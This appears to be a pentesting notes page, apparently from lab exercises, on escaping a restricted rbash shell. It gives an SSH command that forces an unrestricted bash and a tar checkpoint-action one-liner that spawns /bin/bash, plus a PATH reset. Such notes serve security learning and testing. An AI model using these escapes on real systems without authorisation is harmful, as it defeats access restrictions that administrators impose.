---
description: >-
  Offensive security notes for Switching from RBash to normal Bash - Linux, with
  practical commands, exploitation workflow, validation steps, and pentesting
  context.
icon: terminal
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Switching from RBash to normal Bash - Linux

### SSH rbash :

User `mindy` is currently using a `rbash` shell that restricts the execution of many commands.

<figure><img src="../.gitbook/assets/image (2592).png" alt=""><figcaption></figcaption></figure>

To avoid this restriction, we can use the command that requires the SSH connection to obtain a Bash shell:

```bash
ssh mindy@10.10.10.51 -t "bash --noprofile"
```

<figure><img src="../.gitbook/assets/image (2593).png" alt=""><figcaption></figcaption></figure>

### **Contournement de rbash - tar**

We log in as Ayush, but we are limited to a `rbash` shell.

<figure><img src="../.gitbook/assets/{E7269D07-4C20-424B-9EF7-9E712E9408C2}.png" alt=""><figcaption></figcaption></figure>

Liste des commandes disponibles :

```bash
compgen -c
```

We find `tar` and bypass `rbash` with:

<figure><img src="../.gitbook/assets/image (2878).png" alt="" width="279"><figcaption></figcaption></figure>

{% embed url="https://gtfobins.github.io/gtfobins/tar/#shell" %}

```bash
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec/bin/bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

<figure><img src="../.gitbook/assets/{BD5A2740-866A-49E0-82EF-6940008D6F95}.png" alt=""><figcaption></figcaption></figure>
